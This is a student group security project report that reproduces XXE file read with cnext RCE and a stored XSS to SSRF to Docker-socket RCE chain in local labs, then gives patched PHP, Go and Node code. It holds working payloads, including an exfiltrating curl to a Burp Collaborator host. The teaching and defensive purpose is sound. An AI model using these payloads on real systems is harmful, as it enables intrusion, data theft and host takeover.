# Network and Cyber Security — Group Project Report

**Category:** 3.1 Application Security
**Project title:** Exploitation and mitigation of XXE and Stored XSS → SSRF → RCE chains in containerized web applications

| Field | Value |
|-------|-------|
| Group members | Daniil Satyaev, Insaf Garifullin, Arifzhan Narimov |
| Responsibilities | see section 1.1 |
| Repository | *[GitHub/GitLab link — push this folder]* |
| Docker Hub | *[Docker Hub image links]* |
| Demo video | [https://disk.yandex.ru/d/UXU_e4JVtKrIVQ](https://disk.yandex.ru/d/UXU_e4JVtKrIVQ) |

---

## 1. Goal / Tasks of the Project

The goal of this project is to explore two widely exploited web-application vulnerability classes, reproduce realistic **attack scenarios** against intentionally vulnerable applications deployed in **Docker**, and propose concrete **defense mechanisms** (patched code) for each.

We selected two vulnerability chains that together cover the OWASP Top 10 "broken access control / injection / misconfiguration" space:

1. **XML External Entity (XXE) injection** leading to **arbitrary file read (LFI)** and, on vulnerable `glibc`/`libxml2` versions, **Remote Code Execution (RCE)**.
2. **Stored Cross-Site Scripting (XSS)** leading to **account takeover** of an administrator, then **Server-Side Request Forgery (SSRF)** against the exposed Docker socket, ending in **RCE**.

### 1.1 Responsibilities per team member

| Member | Responsibility |
|--------|----------------|
| Daniil Satyaev | XXE lab environment, exploit, and patched `process.php` |
| Insaf Garifullin | XSS + SSRF lab environment and exploit chain |
| Arifzhan Narimov | Defense mechanisms (patched Go/Node code), report writing, demo recording and publishing |

---

## 2. Execution plan / Methodology

We followed a standard AppSec workflow:

1. **Select vulnerabilities** from the CWE community list (CWE-611, CWE-79, CWE-918, CWE-73/CWE-434).
2. **Deploy** each vulnerable application in an isolated Docker environment.
3. **Reconnaissance** — map the attack surface (entry points, parameters, trust boundaries).
4. **Exploit** each vulnerability with a known payload / hand-written PoC.
5. **Observe impact** (data disclosure, account takeover, command execution).
6. **Mitigate** — write a patched version and re-test to confirm the exploit no longer works.
7. **Document** — this report, plus code/configs in an open repository and a demo video.

### 2.1 Infrastructure overview

```
Attacker
   |
   v
Docker host
   |
   |-- XXE lab:  php:7.4-apache  (process.php, XXE)   host port 8090 -> 80
   |
   `-- XSS lab:
        |-- app.local      (Node.js/Express, admin bot)  host port 3000
        |      `-- superagent SSRF -> /var/run/docker.sock  (Docker API)
        `-- storage.app.local (Go file upload service)    host port 8000
```

---

## 3. Attack surface and scenarios description

### Scenario A — XXE (CWE-611)

- **Entry point:** `POST /process.php` on the PHP/Apache service (port 8090 in our deployment).
- **Vulnerable code:** `DOMDocument::loadXML($xmlfile, LIBXML_NOENT | LIBXML_DTDLOAD)` — `LIBXML_NOENT` forces entity substitution and `LIBXML_DTDLOAD` allows external DTD loading, so a custom `<!DOCTYPE>` entity can read local files.
- **Impact:** unauthenticated disclosure of local files (`/etc/passwd`, application source) and, with the `cnext` `glibc` chain (CVE-2024-2961), full RCE on PHP `< 8.3.7`.

### Scenario B — Stored XSS → account takeover → SSRF → RCE (CWE-79, CWE-918)

- **Services:** `app.local:3000` (Node.js/Express portal with an admin "visit my link" bot) and `storage.app.local:8000` (Go file-storage microservice).
- **Vulnerabilities:**
  1. The Go upload handler passes the **user-controlled filename** directly to `os.CreateTemp` as the `pattern` argument. Go's rule — *"if the pattern contains `*`, the random string replaces the last `*`"* — lets an attacker pin the random suffix into the middle of the name (`a*.html` → `a123456789.html`) and keep a dangerous `.html` extension at the end (detailed in §4.4.1).
  2. Uploaded files are served with a **server-mapped `Content-Type`** derived from the extension (`text/html` for `.html`) → the uploaded script is treated as HTML → **stored XSS**.
  3. The admin bot visits any submitted URL while logged in, so the XSS runs in the **admin's session** → account takeover (password change).
  4. The `/admin` endpoint forwards a user-supplied URL through `superagent` with no scheme/host validation → **SSRF** to `http+unix:///var/run/docker.sock` → **RCE** via the Docker API.

---

## 4. Vulnerabilities description (CWE + CVSS)

### 4.1 XXE — CWE-611 (Improper Restriction of XML External Entity Reference)

- **Related CVE:** the RCE escalation relies on **CVE-2024-2961** — `glibc` `iconv()` buffer overflow (Ambionics `cnext` exploit, PHP `< 8.3.7`).
- **CVSS 3.1 (file read):** `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` → **7.5 High**
- **CVSS 3.1 (RCE chain):** `AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` → **8.1 High**

### 4.2 Stored XSS — CWE-79

- **CVSS 3.1:** `AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:H/A:N` → **8.7 High**
  (low-privilege attacker, the admin bot provides the user interaction, scope changes to the admin account)

### 4.3 SSRF — CWE-918 (Server-Side Request Forgery)

- **CVSS 3.1:** `AV:N/AC:L/PR:H/UI:N/S:C/C:H/I:H/A:H` → **9.1 Critical**
  (after admin takeover, no user interaction, full Docker daemon reachability → RCE)

### 4.4 Supporting weaknesses

- **CWE-73** (External Control of File Name / Path) — the upload handler passes the user-controlled filename directly into Go's `os.CreateTemp` and abuses its `*` wildcard semantics (see below).
- **CWE-434** (Unrestricted Upload of File with Dangerous Type) — HTML served as `text/html`.
- **CWE-668** (Exposure of Resource to Wrong Sphere) — `/var/run/docker.sock` mounted into the app container.

#### 4.4.1 The `*` wildcard in Go's `os.CreateTemp` — an unusual filename-abuse vector

This is the most unusual part of the whole chain, so we document it in detail. The vulnerable handler is:

```go
tempFile, err := os.CreateTemp(uploadDir, fileInfo.Filename)
```

`os.CreateTemp(dir, pattern)` does **not** sanitize the `pattern`; it only promises to make the name unique by inserting a random string. The precise rule is: *"If `pattern` includes a `*`, the random string replaces the last `*`; otherwise the random string is appended to the end of the pattern."*

Because the application forwards the **attacker-controlled upload filename** as the `pattern`, the `*` becomes a positional placeholder the attacker can control:

| Supplied filename | `os.CreateTemp` result | Last extension (after `LastIndex(".")`) | Served `Content-Type` |
|-------------------|------------------------|-----------------------------------------|------------------------|
| `default.jpg`     | `default.jpg123456789` | `.jpg123456789` (not in map)            | fallback `image/png`   |
| `a*.html`         | `a123456789.html`      | `.html`                                 | **`text/html`**        |

In other words, the random suffix that Go uses to "protect" the filename can be **pinned into the middle of the name**, so the dangerous extension survives at the end. The server then derives `Content-Type` purely from that surviving extension (`getContentType` → `strings.LastIndex` on `.`) and serves the file as `text/html`. This turns a harmless random-named upload into a predictable, HTML-served stored-XSS artifact (`http://storage.app.local:8000/uploads/a1326227812.html`).

---

## 5. Environment preparation

All environments run with Docker Compose. Docker version used: `29.5.3`, Compose `v5.1.4`.

```bash
# XXE lab
cd xxe
docker compose up -d --build     # exposes 8090 -> 80

# XSS lab
cd xss
docker compose up -d --build     # exposes 3000 and 8000
```

**Note (XXE):** the original `php:7.4-apache` image failed to build because Debian *bullseye* moved to `archive.debian.org`. We fixed the `Dockerfile` by pointing `apt` at the archive and adding `libxml2-dev` for the `dom` extension:

```dockerfile
FROM php:7.4-apache
RUN sed -i 's|deb.debian.org|archive.debian.org|g' /etc/apt/sources.list \
    && sed -i '/debian-security/d' /etc/apt/sources.list \
    && apt-get update && apt-get install --no-install-recommends -y libxml2-dev \
    && docker-php-ext-install dom && apt-get clean
COPY . /var/www/html/
```

**Note (XSS):** the two services resolve each other through Docker's embedded DNS because their `container_name` values are literally `app.local` and `storage.app.local`. The admin bot mounts `/var/run/docker.sock` (Docker Desktop proxy) into the `app.local` container, which is what the final SSRF abuses.

### 5.1 Running environments (screenshots)

**XXE vulnerable app** — `http://127.0.0.1:8090/` (PHP XML submission form):

![XXE vulnerable app form](assets/app_xxe_framed.png)

**XSS portal** — `http://127.0.0.1:3000/` (Node.js/Express login page):

![XSS portal login page](assets/app_xss_framed.png)

**Storage microservice** — `http://127.0.0.1:8000/` (Go file uploader):

![Storage file uploader](assets/app_storage_framed.png)

---

## 6. Exploit steps and defense mechanisms observation

### 6.1 XXE — exploit steps

**Step 1 — confirm external entity resolution (read `/etc/passwd`):**

```http
POST /process.php HTTP/1.1
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY s SYSTEM "file:///etc/passwd">]>
<root><message>&s;</message></root>
```

Observed output (real):

```
Your message has been delivered: root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
...
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
```

![XXE exploit: /etc/passwd disclosed](assets/ev_xxe_passwd.png)

**Step 2 — LFI: read the application's own source via `php://filter`:**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY s SYSTEM "php://filter/convert.base64-encode/resource=process.php">]>
<root><message>&s;</message></root>
```

This returned the base64-encoded `process.php`, confirming full source disclosure.

![XXE LFI: process.php source leaked](assets/ev_xxe_lfi.png)

**Step 3 — RCE via CNEXT (CVE-2024-2961):** we adapted the Ambionics `cnext` exploit for our XXE sink (see [`cnext/cnext-exploit.py`](cnext/cnext-exploit.py)) and executed it against the live container. The exploit abuses `php://filter` chains + the `iconv()` glibc overflow (`ISO-2022-CN-EXT`) to turn file read into command execution:

```bash
python3 cnext-exploit.py -s 5 http://127.0.0.1:8090/process.php \
  "id > /tmp/pwned.txt; hostname >> /tmp/pwned.txt"
```

The run printed `EXPLOIT SUCCESS`, and reading the file back through the XXE confirmed command execution:

```
Your message has been delivered: uid=33(www-data) gid=33(www-data) groups=33(www-data)
1af0b68b8397
```

![CNEXT RCE via XXE: iconv glibc overflow -> command execution](assets/ev_cnext_rce.png)

#### XXE — defense mechanisms

The fix disables entity substitution and DTD loading, blocks network access, and encodes output. See [`xxe/process_fixed.php`](xxe/process_fixed.php):

```php
if (function_exists('libxml_disable_entity_loader')) {
    libxml_disable_entity_loader(true); // PHP < 8.0
}
$dom = new DOMDocument();
if (!$dom->loadXML($xmlfile, LIBXML_NONET)) {   // no LIBXML_NOENT, no LIBXML_DTDLOAD
    http_response_code(400);
    die("Invalid XML");
}
echo "Your message has been delivered: " . htmlspecialchars($message, ENT_QUOTES, 'UTF-8');
```

Additional hardening: upgrade PHP to ≥ 8.3.7 / patch `glibc`, disable `display_errors` in production, add a WAF rule for `<!DOCTYPE`/`SYSTEM`/`ENTITY` payloads.

### 6.2 Stored XSS → SSRF → RCE — exploit steps

**Step 1 — register an attacker account** and obtain a session:

```bash
curl -s -c cookies.txt -X POST -d "username=attacker&password=hacker123" http://127.0.0.1:3000/register
```

**Step 2 — upload the XSS payload as an `.html` file**, abusing the `*` wildcard:

```bash
# payload.html:
<script>fetch("http://app.local:3000/settings",{method:"POST",credentials:"include",
headers:{"Content-Type":"application/x-www-form-urlencoded"},
body:"password=hacked123&image=null"})</script>

curl -s -X POST -F "uploaded_data=@payload.html;filename=a*.html;type=text/html" \
     http://127.0.0.1:8000/upload
# → {"filename":"a1326227812.html"}
```

The server mapped `Content-Type: text/html` (verified with `curl -D -`), so the stored script executes as HTML.

> **Why `a*.html`:** the `*` is consumed by Go's `os.CreateTemp` (see §4.4.1) — the random string replaces the `*`, so the name becomes `a1326227812.html` with the `.html` extension preserved at the end. A plain `payload.html` would have produced `payload.html1326227812` and been served as a non-HTML fallback type, so the `*` is the key that unlocks the stored XSS.

![Stored XSS: a*.html upload served as text/html](assets/ev_xss_upload.png)

**Step 3 — send the link to the admin bot:**

```bash
curl -s -b cookies.txt -X POST -d "message=http://storage.app.local:8000/uploads/a1326227812.html" \
     http://127.0.0.1:3000/visit
# → Bot visited: http://storage.app.local:8000/uploads/a1326227812.html
```

**Step 4 — account takeover:** the bot's session runs the script, which POSTs to `/settings` and changes the admin password. We then logged in with `admin:hacked123` (HTTP 302 → success), confirming the takeover.

![Account takeover: login as admin:hacked123](assets/ev_xss_takeover.png)

**Step 5 — SSRF to the Docker socket (list all host containers):**

```bash
curl -s -b admin_cookies.txt -X POST \
  --data-urlencode "url=http+unix://%2Fvar%2Frun%2Fdocker.sock/containers/json" \
  --data-urlencode "method=GET" --data-urlencode "body=" \
  http://127.0.0.1:3000/admin
```

This returned the full host container list (all `fitness-sub-*` services, `postgres`, `redis`, etc.), proving the Docker daemon is reachable from the app.

![SSRF: docker.sock containers/json discloses the whole host](assets/ev_ssrf.png)

**Step 6 — RCE via `POST /containers/{id}/exec` + `/exec/{id}/start`:**

```bash
# 1) create an exec task
body='{"AttachStdin":false,"AttachStdout":true,"AttachStderr":true,"Cmd":["sh","-c","id && hostname && whoami"]}'
curl -s -b admin_cookies.txt -X POST \
  --data-urlencode "url=http+unix://%2Fvar%2Frun%2Fdocker.sock/containers/vulnerable-xxe-app/exec" \
  --data-urlencode "method=POST" --data-urlencode "body@exec_body.json" \
  http://127.0.0.1:3000/admin
# → {"Id":"c1079e355d531deba2eabd0b85662612bc08f0f39126e598b061f02c113db180"}

# 2) start it (body is an empty JSON object "{}")
echo '{}' > start_body.json
curl -s -b admin_cookies.txt -X POST \
  --data-urlencode "url=http+unix://%2Fvar%2Frun%2Fdocker.sock/exec/<id>/start" \
  --data-urlencode "method=POST" --data-urlencode "body@start_body.json" \
  http://127.0.0.1:3000/admin
```

Decoded command output (real):

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
1af0b68b8397
www-data
```

This confirms arbitrary command execution on the target container.

> **Note on the raw output:** the Docker Engine returns `exec` output as a *multiplexed raw stream* (`application/vnd.docker.raw-stream`): every frame is an 8-byte header (1 byte stream type, 3 reserved bytes, 4-byte big-endian length) followed by the payload. `superagent`/Express hands it back as a Node `Buffer`, which the JSON response serializes as `{"type":"Buffer","data":[...]}`. Stripping the headers (stream type `1` = stdout) reconstructs the command output shown above.

**Step 6 (variant) — out-of-band exfiltration over HTTP (`curl` → Burp Collaborator):**

To avoid decoding the raw stream at all — and to prove outbound connectivity from the compromised container to the internet (OAST) — we instead ran a command that calls back to a Burp Collaborator host with the result embedded in the query string:

```json
{"AttachStdin":false,"AttachStdout":true,"AttachStderr":true,
 "Cmd":["sh","-c","curl https://fwfsrcyespwt03j8yf5s4tv4jvpmdf14.oastify.com?out=`whoami`"]}
```

The `whoami` result is appended to the `out` parameter and lands on the Collaborator server over HTTPS, confirming both command execution and egress from the container:

![RCE: out-of-band whoami exfiltration via curl to Burp Collaborator](assets/ev_rce_oast.png)

![RCE: docker exec executed id/hostname/whoami on the target](assets/ev_rce.png)

#### XSS / SSRF — defense mechanisms

1. **Filename + upload hardening** — see [`xss/go/src/main_fixed.go`](xss/go/src/main_fixed.go): generate a random token name, use a strict extension allow-list, validate image magic bytes, and **never** pass the user filename to `os.CreateTemp`.
2. **Serve uploads safely** — `Content-Type: application/octet-stream` + `X-Content-Type-Options: nosniff` + `Content-Disposition: attachment`.
3. **SSRF protection** — see [`xss/bot/src/main_fixed.js`](xss/bot/src/main_fixed.js): allow only `http/https`, restrict to an explicit host allow-list, and block private/link-local IPs (DNS-rebinding defense).
4. **Additional:** add a CSRF token to `/settings`/`/admin`, set `SameSite=Strict` cookies, and remove the `docker.sock` mount from app containers (or use a non-root container runtime / rootless Docker).

---

## 7. Difficulties faced

1. **XXE image build failure:** Debian *bullseye* packages moved to the archive, so `apt-get update` returned 404. Fixed by redirecting `apt` to `archive.debian.org`.
2. **Port collisions with the host:** port `80` was taken by Docker Desktop and `8080` was shadowed by a local Burp Suite proxy listener, so we remapped the lab to `8090`.
3. **PowerShell argument quoting:** passing a JSON body with quotes from PowerShell to `curl.exe` silently stripped the quotes, which initially made the Docker `exec` call fail with `400`. Fixed by writing the JSON to a file and using `--data-urlencode body@file`.
4. **SSRF → RCE needed the `http+unix://` scheme** with correct URL encoding of the socket path (`%2F`).
5. **Raw-stream buffer output:** the Docker `exec` result arrived as a JSON-serialized `Buffer` (multiplexed raw stream), not plain text. We decoded the 8-byte frames (stdout/stderr headers) to recover the output, then switched to an out-of-band `curl` callback (Burp Collaborator) to read results directly over HTTP.

**New skills acquired:** manual XXE exploitation and `php://filter` LFI, understanding of the `iconv`/`glibc` RCE primitive (CVE-2024-2961), multi-service stored-XSS chains with a headless admin bot, SSRF against the Docker Unix socket via the Docker Engine API, out-of-band (OAST) command exfiltration via Burp Collaborator, exploitation of Go's `os.CreateTemp` `*` wildcard semantics for filename control, and writing defense-in-depth patches (filename allow-listing, magic-byte validation, SSRF egress filtering, DNS-rebinding protection).

---

## 8. Conclusion

We reproduced two real-world attack chains in containerized applications and validated both the exploit and the mitigation for each:

- **XXE** demonstrates that a single unsafe `loadXML` flag (`LIBXML_NOENT | LIBXML_DTDLOAD`) turns an unauthenticated endpoint into a file-disclosure and (on vulnerable `glibc`) RCE vector. The fix is trivial: never enable entity substitution, block network access, and keep PHP/libxml up to date.
- **Stored XSS → SSRF → RCE** shows how three "small" misconfigurations (unsafe filename handling, admin bot visiting untrusted links, and a mounted Docker socket with no egress filtering) chain into full host compromise. The defenses are equally layered: safe upload handling, output/serving hardening, SSRF egress allow-listing, and not exposing the Docker daemon to app containers.

The most important lesson is that vulnerabilities rarely exist in isolation — defense-in-depth across input handling, output encoding, SSRF egress control, and least-privilege container configuration is what prevents a single flaw from escalating to critical impact.

---

## Appendix

### A. Repository / proof-of-concept links

- Code & configurations: *[GitHub/GitLab link — this folder]*
- Docker images: *[Docker Hub links]*
- Demo video: [https://disk.yandex.ru/d/UXU_e4JVtKrIVQ](https://disk.yandex.ru/d/UXU_e4JVtKrIVQ)

### B. Demo script (for the video)

1. `docker compose up -d --build` in `xxe/` and `xss/`.
2. Show the XXE `/etc/passwd` read and `php://filter` LFI.
3. Show CNEXT RCE (`cnext-exploit.py`) and the `/tmp/pwned.txt` read-back.
4. Show the patched `process_fixed.php` returning `Invalid XML` for the same payload.
5. Show the XSS chain: register → upload `a*.html` → `/visit` → login as `admin:hacked123`.
6. Show SSRF `containers/json` and the `exec` → `start` RCE (raw stream + out-of-band `curl` → Collaborator variant).
7. Show the patched Go/Node code rejecting the `.html` upload and the SSRF URL.

### C. File inventory

| Path | Purpose |
|------|---------|
| `xxe/` | Vulnerable PHP XXE lab (Dockerfile, process.php, compose) |
| `xxe/process_fixed.php` | Patched XXE endpoint |
| `cnext/` | Adapted CNEXT (CVE-2024-2961) exploit + README + run scripts |
| `cnext/cnext-exploit.py` | XXE-adapted CNEXT RCE exploit |
| `xss/` | XSS + SSRF lab (Node portal + Go storage, compose) |
| `xss/go/src/main_fixed.go` | Patched upload handler |
| `xss/bot/src/main_fixed.js` | Patched SSRF-safe `/admin` endpoint |
| `assets/ev_rce_oast.png` | Out-of-band RCE exfiltration screenshot (curl → Collaborator) |
